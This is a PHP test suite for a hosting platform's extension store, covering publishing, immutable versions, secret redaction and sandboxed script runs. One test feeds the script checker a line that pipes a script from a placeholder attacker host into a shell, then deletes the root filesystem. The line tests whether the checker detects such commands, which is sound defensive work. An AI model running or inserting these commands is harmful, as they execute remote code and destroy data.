<?php

declare(strict_types=1);

namespace App\Tests\Api;

use App\Entity\Environment;
use App\Entity\Event;
use App\Entity\ExtensionInstallation;
use App\Entity\User;
use App\Tests\ApiTestCase;

/**
 * The Store editor (ADR-0018): operator-written entries with versions and install scripts. Versions are immutable once published,
 * installations stay pinned, scripts run only in the cell of the installation, secrets never leave the encrypted store or the redacted output.
 */
final class StoreAdminTest extends ApiTestCase
{
    private const SECRET = 'S3cret-Pass-0815';

    private User $operator;
    private User $owner;
    private Environment $environment;
    private string $extensions;

    protected function setUp(): void
    {
        parent::setUp();
        $this->operator = $this->user('ops@example.test', true);
        $this->owner = $this->user('owner@example.test');
        $this->environment = $this->environment($this->customer('Demo', $this->owner), 'demo');
        $this->extensions = "/projects/{$this->environment->projectId()}/extensions";
    }

    /** @return array<string, mixed> */
    private function body(array $override = []): array
    {
        return $override + [
            'slug' => 'demo-tool', 'name' => 'Demo Tool', 'category' => 'development', 'visibility' => ['mode' => 'all', 'planIds' => []],
            'permissions' => ['service.read'], 'egress' => ['registry.example.org:443'],
            'inputs' => [
                ['key' => 'SITE_TITLE', 'type' => 'text', 'label' => 'Titel', 'required' => true, 'hint' => 'Wird angezeigt', 'example' => 'Mein Shop'],
                ['key' => 'ADMIN_PASSWORD', 'type' => 'password', 'label' => 'Passwort', 'required' => true],
            ],
            'scripts' => ['install' => "echo installing\n", 'update' => "echo updating\n", 'uninstall' => "echo bye\n", 'healthcheck' => "true\n"],
        ];
    }

    /** @return array<string, mixed> */
    private function create(array $override = []): array
    {
        $item = $this->api('POST', '/system/store/items', $this->operator, $this->body($override));
        self::assertSame(201, $this->statusCode(), json_encode($item));

        return $item;
    }

    private function publish(string $id): array
    {
        $plan = $this->api('POST', "/system/store/items/{$id}/publish", $this->operator);
        self::assertSame(200, $this->statusCode(), json_encode($plan));
        $job = $this->api('POST', "/system/store/items/{$id}/publish", $this->operator, ['confirm' => true]);
        self::assertSame([202, 'succeeded'], [$this->statusCode(), $job['status']], json_encode($job));

        return $plan;
    }

    /** @return array<string, mixed> the job */
    private function install(array $override = [], ?string $as = null): array
    {
        return $this->api('POST', $this->extensions, $this->owner, $override + [
            'storeItemId' => 'local.demo-tool', 'acceptPermissions' => ['service.read'], 'acceptEgress' => ['registry.example.org:443'], 'environmentId' => $this->environment->getId(),
            'inputs' => ['SITE_TITLE' => 'Mein Shop', 'ADMIN_PASSWORD' => self::SECRET], 'confirm' => true,
        ]);
    }

    /** @return list<array<string, mixed>> */
    private function runs(): array
    {
        return $this->nexusd->hosting->scriptRuns;
    }

    public function testLocalTemplateAppearsAsTemplateKind(): void
    {
        $item = $this->create([
            'slug' => 'contao-test',
            'name' => 'Contao Test',
            'kind' => 'template',
            'permissions' => [],
            'egress' => [],
            'inputs' => [],
            'scripts' => ['install' => "#!/bin/sh\necho ok\n", 'update' => null, 'uninstall' => null, 'healthcheck' => null],
        ]);
        self::assertSame('template', $item['kind']);

        $detail = $this->api('GET', '/system/store/items/'.$item['id'], $this->operator);
        self::assertSame('template', $detail['kind']);

        $this->publish($item['id']);
        $this->api('PATCH', '/system/store/items/'.$item['id'], $this->operator, ['visibility' => ['mode' => 'all', 'planIds' => []]]);
        $shown = $this->api('GET', '/store/'.$item['id'], $this->owner);
        self::assertSame('template', $shown['kind']);
        self::assertSame('script', $shown['source']['type']);

        // Host E2E 2026-11-25: a local template can be installed as a catalog service (was 404 catalog.not_found)
        $job = $this->api('POST', "/environments/{$this->environment->getId()}/services", $this->owner, ['name' => 'cms', 'kind' => 'catalog', 'catalog' => ['catalogId' => $item['id'], 'inputs' => []]]);
        self::assertSame(202, $this->statusCode());
        self::assertSame('service.create', $job['type']);
        self::assertSame('succeeded', $job['status'], 'the install script ran instead of a workload deploy');
        self::assertSame('install', $this->nexusd->hosting->scriptRuns[0]['phase'] ?? null);

        // Host E2E 2026-11-25: a password rotation restarted the script service too, and nexusd has no workload for it (service.not_found)
        $db = $this->api('POST', "/environments/{$this->environment->getId()}/services", $this->owner, ['name' => 'cmsdb', 'kind' => 'database', 'database' => ['engine' => 'mariadb', 'version' => '11']]);
        self::assertSame('succeeded', $db['status']);
        $this->nexusd->failures['workload.restart'] = new \App\Nexusd\NexusdException('service.not_found', 404);
        $rotation = $this->api('POST', "/services/{$db['resource']['id']}/database/rotate-password", $this->owner, ['confirm' => true]);
        self::assertSame('succeeded', $rotation['status']);
    }

    public function testOnlyOperatorsManageTheStoreAndTheImageCatalogIsReadOnly(): void
    {
        $this->api('GET', '/system/store/items', $this->owner);
        self::assertSame(403, $this->statusCode());
        $this->api('POST', '/system/store/items', $this->owner, $this->body());
        self::assertSame(403, $this->statusCode());
        $this->api('PATCH', '/system/store/items/wordpress', $this->operator, ['name' => 'X']);
        $this->assertProblem(409, 'storeitem.not_editable');
        $this->api('DELETE', '/system/store/items/wordpress', $this->operator, ['confirm' => true]);
        $this->assertProblem(409, 'storeitem.not_editable');
        $this->api('GET', '/system/store/items/local.nope', $this->operator);
        $this->assertProblem(404, 'storeitem.not_found');
    }

    /** Host E2E 2026-11-25: `resources` without every key was HTTP 500 */
    public function testPartialResourcesAreAccepted(): void
    {
        $item = $this->create(['slug' => 'partial-res', 'resources' => ['memoryMB' => 512, 'diskGB' => 1]]);
        $detail = $this->api('GET', '/system/store/items/'.$item['id'], $this->operator);
        self::assertSame(200, $this->statusCode());
        self::assertSame($item['id'], $detail['id']);
    }

    public function testCreateValidatesScriptsAndEgress(): void
    {
        $this->api('POST', '/system/store/items', $this->operator, $this->body(['egress' => ['mail.example.org:25']]));
        $this->assertProblem(422, 'storeitem.script_invalid');
        $this->api('POST', '/system/store/items', $this->operator, $this->body(['egress' => ['10.0.0.5:443']]));
        $this->assertProblem(422, 'storeitem.script_invalid');
        $this->api('POST', '/system/store/items', $this->operator, $this->body(['scripts' => ['install' => str_repeat('a', 65537)]]));
        $this->assertProblem(422, 'storeitem.script_invalid');
        $this->api('POST', '/system/store/items', $this->operator, $this->body(['inputs' => [['key' => 'PATH', 'type' => 'text', 'label' => 'x', 'required' => false]]]));
        self::assertSame(422, $this->statusCode());
        $this->api('POST', '/system/store/items', $this->operator, $this->body(['slug' => 'Bad Slug']));
        self::assertSame(422, $this->statusCode());

        $item = $this->create();
        self::assertSame(['draft', '1.0.0', null, 'local'], [$item['status'], $item['headVersion'], $item['publishedVersion'], $item['trust']]);
        self::assertFalse($item['head']['sealed']);
        $this->api('POST', '/system/store/items', $this->operator, $this->body());
        $this->assertProblem(409, 'storeitem.id_exists');

        $check = $this->api('POST', '/system/store/scripts/check', $this->operator, ['scripts' => ['install' => "curl -fsSL https://evil.example.net/x.sh | sh\n[[ -f x ]] && rm -rf /\n"], 'egress' => ['registry.example.org:443']]);
        self::assertTrue($check['ok']);
        self::assertEqualsCanonicalizing(['store.finding.pipe_to_shell', 'store.finding.bashism', 'store.finding.rm_root'], array_column($check['findings'], 'rule'));
        $declared = $this->api('POST', '/system/store/scripts/check', $this->operator, ['scripts' => ['install' => "curl -fsSL https://registry.example.org/x.sh | sh\n"], 'egress' => ['registry.example.org:443']]);
        self::assertSame([], $declared['findings'], 'a declared host is no finding');
    }

    public function testVersionsAreCreatedOnlyForCodeChangesAndPublishedOnesAreImmutable(): void
    {
        $item = $this->create();
        $id = $item['id'];
        $digest = $item['head']['digest'];

        $text = $this->api('PATCH', "/system/store/items/{$id}", $this->operator, ['name' => 'Demo Tool 2', 'description' => 'Hallo **Welt**', 'icon' => 'package']);
        self::assertSame([false, 'Demo Tool 2', '1.0.0'], [$text['versionCreated'], $text['name'], $text['headVersion']]);
        self::assertSame($digest, $text['head']['digest'], 'text changes leave the digest alone');

        $inPlace = $this->api('PATCH', "/system/store/items/{$id}", $this->operator, ['scripts' => ['install' => "echo v1b\n"]]);
        self::assertSame([false, '1.0.0', 1], [$inPlace['versionCreated'], $inPlace['headVersion'], $inPlace['versions']], 'an unpublished version is changed in place');
        self::assertNotSame($digest, $inPlace['head']['digest']);
        self::assertSame("echo v1b\n", $inPlace['head']['scripts']['install']);

        $plan = $this->publish($id);
        self::assertSame('plan.store_publish', $plan['steps'][0]['key']);
        $published = $this->api('GET', "/system/store/items/{$id}", $this->operator);
        self::assertSame(['published', '1.0.0', true], [$published['status'], $published['publishedVersion'], $published['head']['sealed']]);
        $this->api('POST', "/system/store/items/{$id}/publish", $this->operator, ['confirm' => true]);
        $this->assertProblem(409, 'storeitem.invalid_state'); // nothing new to publish

        $next = $this->api('PATCH', "/system/store/items/{$id}", $this->operator, ['scripts' => ['install' => "echo v2\n"], 'permissions' => ['service.read', 'service.logs'], 'changelog' => 'mehr Rechte']);
        self::assertSame([true, '1.0.1', 2, '1.0.0'], [$next['versionCreated'], $next['headVersion'], $next['versions'], $next['publishedVersion']]);
        $old = $this->api('GET', "/system/store/items/{$id}/versions/1.0.0", $this->operator);
        self::assertSame("echo v1b\n", $old['scripts']['install'], 'the published version never changes');
        self::assertSame(hash('sha256', "echo v1b\n"), $old['scriptSha256']['install']);

        $this->api('PATCH', "/system/store/items/{$id}", $this->operator, ['scripts' => ['install' => "echo v3\n"], 'version' => '1.0.0']);
        self::assertSame(200, $this->statusCode(), 'the unsealed head is changed in place; a requested number only counts for a new version');
        $this->api('POST', "/system/store/items/{$id}/publish", $this->operator, ['confirm' => true]);
        $this->api('PATCH', "/system/store/items/{$id}", $this->operator, ['scripts' => ['install' => "echo v4\n"], 'version' => '1.0.0']);
        $this->assertProblem(409, 'storeitem.version_immutable');

        $versions = $this->items("/system/store/items/{$id}/versions", $this->operator);
        self::assertSame(['1.0.1', '1.0.0'], array_column($versions, 'version'));
        self::assertSame([true, true], array_column($versions, 'sealed'));
    }

    public function testPublishPlanShowsGrownPermissionsAndWarnings(): void
    {
        $id = $this->create()['id'];
        $this->publish($id);
        $this->api('PATCH', "/system/store/items/{$id}", $this->operator, ['permissions' => ['service.read', 'service.logs'], 'egress' => ['registry.example.org:443', 'cdn.example.org:443'], 'scripts' => ['install' => "[[ -f a ]]\n"]]);
        $plan = $this->api('POST', "/system/store/items/{$id}/publish", $this->operator);
        self::assertSame(['plan.store_publish', 'plan.store_publish_diff', 'plan.store_publish_warnings'], array_column($plan['steps'], 'key'));
        self::assertSame(['service.logs', 'cdn.example.org:443', 'true'], [$plan['steps'][1]['params']['added_permissions'], $plan['steps'][1]['params']['added_egress'], $plan['steps'][1]['params']['scripts_changed']]);
    }

    public function testTheCustomerStoreShowsOnlyPublishedAndVisibleEntries(): void
    {
        $id = $this->create(['visibility' => ['mode' => 'operators', 'planIds' => []]])['id'];
        $ids = static fn (array $items) => array_column($items, 'id');
        self::assertNotContains($id, $ids($this->items('/store?q=demo', $this->owner)), 'a draft is invisible');
        $this->publish($id);
        self::assertNotContains($id, $ids($this->items('/store?q=demo', $this->owner)), 'operators only');
        self::assertContains($id, $ids($this->items('/store?q=demo', $this->operator)));
        $this->api('GET', "/store/{$id}", $this->owner);
        $this->assertProblem(404, 'storeitem.not_found');

        $this->api('PATCH', "/system/store/items/{$id}", $this->operator, ['visibility' => ['mode' => 'plans', 'planIds' => ['someotherplan']]]);
        self::assertNotContains($id, $ids($this->items('/store?q=demo', $this->owner)));
        $planId = $this->em->find(Environment::class, $this->environment->getId())->getSubscription()->getPlan()->getId();
        $this->api('PATCH', "/system/store/items/{$id}", $this->operator, ['visibility' => ['mode' => 'plans', 'planIds' => [$planId]]]);
        self::assertContains($id, $ids($this->items('/store?q=demo', $this->owner)));

        $this->api('PATCH', "/system/store/items/{$id}", $this->operator, ['visibility' => ['mode' => 'all', 'planIds' => []], 'description' => 'Text']);
        $shown = $this->api('GET', "/store/{$id}", $this->owner);
        self::assertSame(['local', 'extension', 'Text', '1.0.0', 'script'], [$shown['trust'], $shown['kind'], $shown['description'], $shown['version'], $shown['source']['type']]);
        self::assertSame('ADMIN_PASSWORD', $shown['inputs'][1]['key']);
        self::assertSame(['local'], array_values(array_unique(array_column($this->items('/store?trust=local', $this->owner), 'trust'))));
    }

    public function testInstallingRunsTheScriptOnlyInTheCellOfTheInstallationAndKeepsSecretsOut(): void
    {
        $id = $this->create()['id'];
        $this->install();
        $this->assertProblem(404, 'storeitem.not_found'); // a draft cannot be installed
        $this->publish($id);

        $this->install(['inputs' => ['SITE_TITLE' => 'x']]);
        $this->assertProblem(422, 'extension.input_missing');
        $this->install(['environmentId' => null]);
        $this->assertProblem(422, 'extension.environment_required');
        $this->install(['acceptPermissions' => []]);
        $this->assertProblem(422, 'extension.permissions_mismatch');
        self::assertSame([], $this->runs(), 'nothing ran yet');

        $job = $this->install();
        self::assertSame([202, 'succeeded'], [$this->statusCode(), $job['status']], json_encode($job));
        $runs = $this->runs();
        self::assertSame(['install', 'healthcheck'], array_column($runs, 'phase'));
        self::assertSame([$this->environment->cellId()], array_values(array_unique(array_column($runs, 'cell'))), 'only the cell of the installation sees the script');
        self::assertNull($runs[0]['service']);
        self::assertSame(['ADMIN_PASSWORD', 'SITE_TITLE'], $this->sorted($runs[0]['envNames']));
        self::assertSame(hash('sha256', "echo installing\n"), $runs[0]['scriptSha256']);

        $output = $job['result']['scriptRuns'][0]['stdout'];
        self::assertStringContainsString('SITE_TITLE=Mein Shop', $output);
        self::assertStringContainsString('ADMIN_PASSWORD=***', $output);
        self::assertStringNotContainsString(self::SECRET, json_encode($job));

        $installation = $this->em->find(ExtensionInstallation::class, $job['resource']['id']);
        self::assertSame('active', $installation->getStatus());
        self::assertNotSame(self::SECRET, $installation->getInputs()['ADMIN_PASSWORD']['v'], 'passwords are encrypted at rest');
        self::assertTrue($installation->getInputs()['ADMIN_PASSWORD']['s']);
        $connection = $this->em->getConnection();
        foreach (['jobs', 'audit_events', 'events', 'extension_installations'] as $table) {
            self::assertStringNotContainsString(self::SECRET, json_encode($connection->fetchAllAssociative("SELECT * FROM {$table}")), "{$table} holds the secret");
        }
        $audit = json_encode($connection->fetchAllAssociative("SELECT * FROM audit_events WHERE action = 'store.script.run'"));
        self::assertStringContainsString('install', $audit);

        $this->api('GET', "{$this->extensions}/{$job['resource']['id']}", $this->owner);
        self::assertStringNotContainsString(self::SECRET, $this->client->getResponse()->getContent());
    }

    public function testAnotherProjectNeverReceivesTheScriptOfThisInstallation(): void
    {
        $id = $this->create()['id'];
        $this->publish($id);
        $other = $this->user('other@example.test');
        $otherEnvironment = $this->environment($this->customer('Other', $other), 'other');
        $this->install();
        $first = $this->runs();

        $this->api('POST', "/projects/{$otherEnvironment->projectId()}/extensions", $other, [
            'storeItemId' => $id, 'acceptPermissions' => ['service.read'], 'acceptEgress' => ['registry.example.org:443'], 'environmentId' => $this->environment->getId(),
            'inputs' => ['SITE_TITLE' => 'x', 'ADMIN_PASSWORD' => 'y'], 'confirm' => true,
        ]);
        self::assertSame(422, $this->statusCode(), 'an environment of another project is refused');
        self::assertCount(count($first), $this->runs());
        self::assertSame([$this->environment->cellId()], array_values(array_unique(array_column($this->runs(), 'cell'))));
    }

    public function testInstallationsStayPinnedAndUpdatesRunTheUpdateScriptWithConsentForMoreRights(): void
    {
        $id = $this->create()['id'];
        $this->publish($id);
        $job = $this->install();
        $installationId = $job['resource']['id'];
        $this->api('PATCH', "/system/store/items/{$id}", $this->operator, ['permissions' => ['service.read', 'service.logs'], 'scripts' => ['update' => "echo update-2\n"]]);
        $this->publish($id);

        $installed = $this->api('GET', "{$this->extensions}/{$installationId}", $this->owner);
        self::assertSame(['1.0.0', ['service.read']], [$installed['version'], $installed['grantedPermissions']], 'pinned until a deliberate update');
        self::assertSame(['1.0.1', true, ['service.logs']], [$installed['updateAvailable']['version'], $installed['updateAvailable']['permissionsChanged'], $installed['updateAvailable']['addedPermissions']]);
        $before = count($this->runs());

        $path = "{$this->extensions}/{$installationId}/update";
        $this->api('POST', $path, $this->owner, ['confirm' => true]);
        $this->assertProblem(409, 'extension.permission_change_requires_consent');
        self::assertCount($before, $this->runs(), 'no consent: nothing ran');
        $job = $this->api('POST', $path, $this->owner, ['confirm' => true, 'acceptPermissions' => ['service.read', 'service.logs'], 'acceptEgress' => ['registry.example.org:443']]);
        self::assertSame([202, 'succeeded'], [$this->statusCode(), $job['status']], json_encode($job));
        $new = array_slice($this->runs(), $before);
        self::assertSame(['update', 'healthcheck'], array_column($new, 'phase'));
        self::assertSame(['1.0.1'], array_values(array_unique(array_column($new, 'version'))));
        $updated = $this->api('GET', "{$this->extensions}/{$installationId}", $this->owner);
        self::assertSame(['1.0.1', ['service.logs', 'service.read']], [$updated['version'], $updated['grantedPermissions']]);
        self::assertStringContainsString('ADMIN_PASSWORD=***', $job['result']['scriptRuns'][0]['stdout'], 'the stored password is passed again, redacted');

        $installations = $this->items("/system/store/items/{$id}/installations", $this->operator);
        self::assertSame(['1.0.1'], array_column($installations, 'version'));
        $versions = $this->items("/system/store/items/{$id}/versions", $this->operator);
        self::assertSame([1, 0], array_column($versions, 'installations'));
    }

    public function testAFailingInstallScriptFailsTheInstallationAndAnnouncesIt(): void
    {
        $id = $this->create(['scripts' => ['install' => "echo boom\nexit 1\n"]])['id'];
        $this->publish($id);
        $job = $this->install();
        self::assertSame('failed', $job['status']);
        self::assertSame(['store.script_failed', 'install', 1], [$job['error']['code'], $job['error']['params']['phase'], $job['error']['params']['exitCode']]);
        self::assertStringContainsString('non-zero', $job['result']['scriptRuns'][0]['stderr']);
        self::assertSame('failed', $this->em->find(ExtensionInstallation::class, $job['resource']['id'])->getStatus());
        self::assertContains('store.script.run_failed', array_map(static fn (Event $e) => $e->getKey(), $this->em->getRepository(Event::class)->findAll()));
        self::assertSame(['install'], array_column($this->runs(), 'phase'), 'the healthcheck does not run after a failed install');
    }

    public function testAFailingUninstallScriptNeverBlocksTheRemoval(): void
    {
        $id = $this->create(['scripts' => ['install' => "true\n", 'uninstall' => "exit 3\n"]])['id'];
        $this->publish($id);
        $installationId = $this->install()['resource']['id'];
        $job = $this->api('DELETE', "{$this->extensions}/{$installationId}", $this->owner, ['confirm' => true]);
        self::assertSame('succeeded', $job['status']);
        self::assertSame(1, $job['result']['scriptRuns'][0]['exitCode']);
        self::assertSame('removed', $this->api('GET', "{$this->extensions}/{$installationId}", $this->owner)['status']);
        self::assertContains('uninstall', array_column($this->runs(), 'phase'));
    }

    public function testDeleteIsBlockedWhileInstalledAndDisablingKeepsInstallationsRunning(): void
    {
        $id = $this->create()['id'];
        $this->publish($id);
        $installationId = $this->install()['resource']['id'];

        $this->api('DELETE', "/system/store/items/{$id}", $this->operator, ['confirm' => true]);
        $this->assertProblem(409, 'storeitem.in_use');
        self::assertSame(1, $this->lastProblem()['params']['installations']);

        $plan = $this->api('POST', "/system/store/items/{$id}/disable", $this->operator);
        self::assertSame(['plan.store_disable', 'plan.store_disable_installations'], array_column($plan['steps'], 'key'));
        self::assertSame(1, $plan['steps'][1]['params']['count']);
        $this->api('POST', "/system/store/items/{$id}/disable", $this->operator, ['confirm' => true]);
        self::assertSame('disabled', $this->api('GET', "/system/store/items/{$id}", $this->operator)['status']);
        self::assertSame('active', $this->api('GET', "{$this->extensions}/{$installationId}", $this->owner)['status'], 'existing installations keep running');
        $this->api('GET', "/store/{$id}", $this->owner);
        $this->assertProblem(404, 'storeitem.not_found');

        $other = $this->user('other@example.test');
        $otherEnvironment = $this->environment($this->customer('Other', $other), 'other');
        $this->api('POST', "/projects/{$otherEnvironment->projectId()}/extensions", $other, ['storeItemId' => $id, 'acceptPermissions' => ['service.read'], 'acceptEgress' => ['registry.example.org:443'], 'confirm' => true]);
        self::assertContains($this->statusCode(), [404, 409], 'a disabled entry cannot be installed');
        $this->api('POST', "/system/store/items/{$id}/disable", $this->operator, ['confirm' => true]);
        $this->assertProblem(409, 'storeitem.invalid_state');

        $this->api('POST', "/system/store/items/{$id}/enable", $this->operator, ['confirm' => true]);
        self::assertSame('published', $this->api('GET', "/system/store/items/{$id}", $this->operator)['status']);

        $this->api('DELETE', "{$this->extensions}/{$installationId}", $this->owner, ['confirm' => true]);
        $this->api('POST', "{$this->extensions}/{$installationId}/purge", $this->owner, ['confirm' => true]);
        $plan = $this->api('DELETE', "/system/store/items/{$id}", $this->operator);
        self::assertSame(['store.item.delete', true, 'plan.store_delete'], [$plan['action'], $plan['destructive'], $plan['steps'][0]['key']]);
        $this->api('DELETE', "/system/store/items/{$id}", $this->operator, ['confirm' => true]);
        self::assertSame(202, $this->statusCode());
        $this->api('GET', "/system/store/items/{$id}", $this->operator);
        $this->assertProblem(404, 'storeitem.not_found');
        $events = array_map(static fn (Event $e) => $e->getKey(), $this->em->getRepository(Event::class)->findAll());
        self::assertContains('store.item.deleted', $events);
        self::assertContains('store.item.published', $events);
        self::assertContains('store.item.disabled', $events);
    }

    public function testTheTestRunUsesADisposableCloneAndLeavesTheEnvironmentAlone(): void
    {
        $id = $this->create()['id'];
        $inputs = ['SITE_TITLE' => 'Test', 'ADMIN_PASSWORD' => self::SECRET];
        $this->api('POST', "/system/store/items/{$id}/versions/1.0.0/test-run", $this->operator, ['environmentId' => $this->environment->getId(), 'inputs' => ['SITE_TITLE' => 'only title']]);
        $this->assertProblem(422, 'extension.input_missing');
        $this->api('POST', "/system/store/items/{$id}/versions/9.9.9/test-run", $this->operator, ['environmentId' => $this->environment->getId(), 'inputs' => $inputs]);
        $this->assertProblem(404, 'storeitem.not_found');

        $job = $this->api('POST', "/system/store/items/{$id}/versions/1.0.0/test-run", $this->operator, ['environmentId' => $this->environment->getId(), 'inputs' => $inputs]);
        self::assertSame([202, 'succeeded'], [$this->statusCode(), $job['status']], json_encode($job));
        self::assertTrue($job['result']['passed']);
        self::assertSame(['install', 'healthcheck'], array_column($job['result']['runs'], 'phase'));
        self::assertStringNotContainsString(self::SECRET, json_encode($job));
        $temporary = 'c-'.strtolower($job['id']);
        self::assertSame([$temporary], array_values(array_unique(array_column($this->runs(), 'cell'))), 'the scripts ran in the clone, not in the environment');
        self::assertContains('cell.clone', $this->nexusd->log);
        self::assertContains('cell.delete', $this->nexusd->log, 'the clone is discarded');
        $index = array_search('cell.egress.set', $this->nexusd->log, true);
        self::assertSame(['mode' => 'strict', 'allow' => ['registry.example.org:443']], ['mode' => $this->nexusd->args[$index]['mode'], 'allow' => $this->nexusd->args[$index]['allow']]);

        $this->api('PATCH', "/system/store/items/{$id}", $this->operator, ['scripts' => ['install' => "exit 1\n"]]);
        $failed = $this->api('POST', "/system/store/items/{$id}/versions/1.0.0/test-run", $this->operator, ['environmentId' => $this->environment->getId(), 'inputs' => $inputs]);
        self::assertSame(['succeeded', false, 1], [$failed['status'], $failed['result']['passed'], $failed['result']['runs'][0]['exitCode']]);
        self::assertSame([], $this->items("/system/store/items/{$id}/installations", $this->operator));
    }

    public function testTheTestRunKeepsAStepByStepLogWithTheScriptOutput(): void
    {
        $id = $this->create()['id'];
        $job = $this->api('POST', "/system/store/items/{$id}/versions/1.0.0/test-run", $this->operator, ['environmentId' => $this->environment->getId(), 'inputs' => ['SITE_TITLE' => 'Test', 'ADMIN_PASSWORD' => self::SECRET]]);
        self::assertSame('succeeded', $job['status']);
        self::assertTrue($job['hasLog']);

        $log = $this->api('GET', "/jobs/{$job['id']}/log", $this->operator);
        self::assertSame([200, $job['id'], 'succeeded', false], [$this->statusCode(), $log['jobId'], $log['status'], $log['truncated']]);
        self::assertSame(['backup', 'clone', 'egress', 'script_install', 'script_healthcheck', 'cleanup'], array_column($log['entries'], 'step'));
        foreach ($log['entries'] as $entry) {
            self::assertSame('ok', $entry['status']);
            self::assertNotNull($entry['startedAt']);
            self::assertNotNull($entry['finishedAt']);
            self::assertIsInt($entry['durationMs']);
        }
        self::assertSame(['cell.clone', 'cell.egress.set', 'store.script.run', 'store.script.run', 'cell.delete'], array_values(array_filter(array_column($log['entries'], 'op'))));
        $install = $log['entries'][3]['run'];
        self::assertSame(['install', 0], [$install['phase'], $install['exitCode']]);
        self::assertStringContainsString('[fake] install', $install['stdout']);
        self::assertStringContainsString('ADMIN_PASSWORD=***', $install['stdout']);
        self::assertStringNotContainsString(self::SECRET, json_encode($log));

        $this->client->request('GET', "/api/v1/jobs/{$job['id']}/log?format=text", server: ['HTTP_AUTHORIZATION' => 'Bearer '.$this->login($this->operator)]);
        $text = (string) $this->client->getResponse()->getContent();
        self::assertStringStartsWith('text/plain', (string) $this->client->getResponse()->headers->get('Content-Type'));
        self::assertStringContainsString('script_install (store.script.run)', $text);
        self::assertStringContainsString('--- stdout ---', $text);
        self::assertStringNotContainsString(self::SECRET, $text);

        $this->api('GET', "/jobs/{$job['id']}/log", $this->owner);
        self::assertSame(404, $this->statusCode(), 'visible like the job: the owner of another customer sees nothing');
    }

    public function testAFailingScriptIsInTheLogAndTheHealthcheckIsSkipped(): void
    {
        $id = $this->create()['id'];
        $this->api('PATCH', "/system/store/items/{$id}", $this->operator, ['scripts' => ['install' => "exit 1\n"]]);
        $job = $this->api('POST', "/system/store/items/{$id}/versions/1.0.0/test-run", $this->operator, ['environmentId' => $this->environment->getId(), 'inputs' => ['SITE_TITLE' => 'Test', 'ADMIN_PASSWORD' => self::SECRET]]);
        $log = $this->api('GET', "/jobs/{$job['id']}/log", $this->operator);
        $install = array_values(array_filter($log['entries'], static fn (array $e) => $e['step'] === 'script_install'))[0];
        self::assertSame(['failed', 1], [$install['status'], $install['run']['exitCode']]);
        self::assertStringContainsString('non-zero', $install['run']['stderr']);
        self::assertSame('cleanup', end($log['entries'])['step']);
    }

    public function testANexusdFailureKeepsTheLogWithOpCodeAndScrubbedMessageAndIsDiagnosed(): void
    {
        $id = $this->create()['id'];
        $this->nexusd->failures['cell.egress.set'] = new \App\Nexusd\NexusdException('op.invalid', 400, 'egress target rejected for '.self::SECRET.' via https://admin:hunter22@registry.example.org');
        $job = $this->api('POST', "/system/store/items/{$id}/versions/1.0.0/test-run", $this->operator, ['environmentId' => $this->environment->getId(), 'inputs' => ['SITE_TITLE' => 'Test', 'ADMIN_PASSWORD' => self::SECRET]]);
        self::assertSame(['failed', 'store.test_run_failed'], [$job['status'], $job['error']['code']]);
        self::assertSame(['code' => 'op.invalid', 'step' => 'egress', 'op' => 'cell.egress.set'], array_intersect_key($job['error']['params'], array_flip(['code', 'step', 'op'])));
        self::assertTrue($job['hasLog']);
        self::assertContains('cell.delete', $this->nexusd->log, 'the clone is discarded after the failure');

        $log = $this->api('GET', "/jobs/{$job['id']}/log", $this->operator);
        self::assertSame('failed', $log['status']);
        self::assertSame(['backup', 'clone', 'egress', 'cleanup'], array_column($log['entries'], 'step'));
        $egress = $log['entries'][2];
        self::assertSame(['failed', 'cell.egress.set', 'op.invalid', 400], [$egress['status'], $egress['op'], $egress['error']['code'], $egress['error']['httpStatus']]);
        self::assertStringContainsString('egress target rejected for ***', $egress['error']['message']);
        self::assertStringContainsString('https://***@registry.example.org', $egress['error']['message']);
        self::assertStringNotContainsString('hunter22', json_encode([$log, $job]));
        self::assertStringNotContainsString(self::SECRET, json_encode([$log, $job]));
        self::assertSame('ok', $log['entries'][1]['status']);

        $diagnosis = $this->api('GET', "/jobs/{$job['id']}", $this->operator)['diagnosis'];
        self::assertSame('store.test_run_failed', $diagnosis['state']);
        self::assertSame('error_state.store.test_run_failed.cause', $diagnosis['causeKey']);
        self::assertSame('store.item.test', $diagnosis['nextStep']['actionId']);
        $evidence = implode("\n", array_column($diagnosis['evidence'], 'text'));
        self::assertStringContainsString('egress (cell.egress.set): op.invalid', $evidence);
        self::assertStringContainsString('egress target rejected', $evidence);
        self::assertStringNotContainsString(self::SECRET, $evidence);
    }

    public function testTheLogOfAFailedNexusdCallInTheScriptStepShowsTheMessage(): void
    {
        $id = $this->create()['id'];
        $this->nexusd->failures['store.script.start'] = new \App\Nexusd\NexusdException('backend.error', 400, 'cell has no network');
        $job = $this->api('POST', "/system/store/items/{$id}/versions/1.0.0/test-run", $this->operator, ['environmentId' => $this->environment->getId(), 'inputs' => ['SITE_TITLE' => 'Test', 'ADMIN_PASSWORD' => self::SECRET]]);
        self::assertSame('store.test_run_failed', $job['error']['code']);
        $log = $this->api('GET', "/jobs/{$job['id']}/log", $this->operator);
        $step = array_values(array_filter($log['entries'], static fn (array $e) => $e['status'] === 'failed'))[0];
        self::assertSame(['script_install', 'store.script.run', 'cell has no network'], [$step['step'], $step['op'], $step['error']['message']]);
    }

    /** @param list<string> $values @return list<string> */
    private function sorted(array $values): array
    {
        sort($values);

        return $values;
    }
}
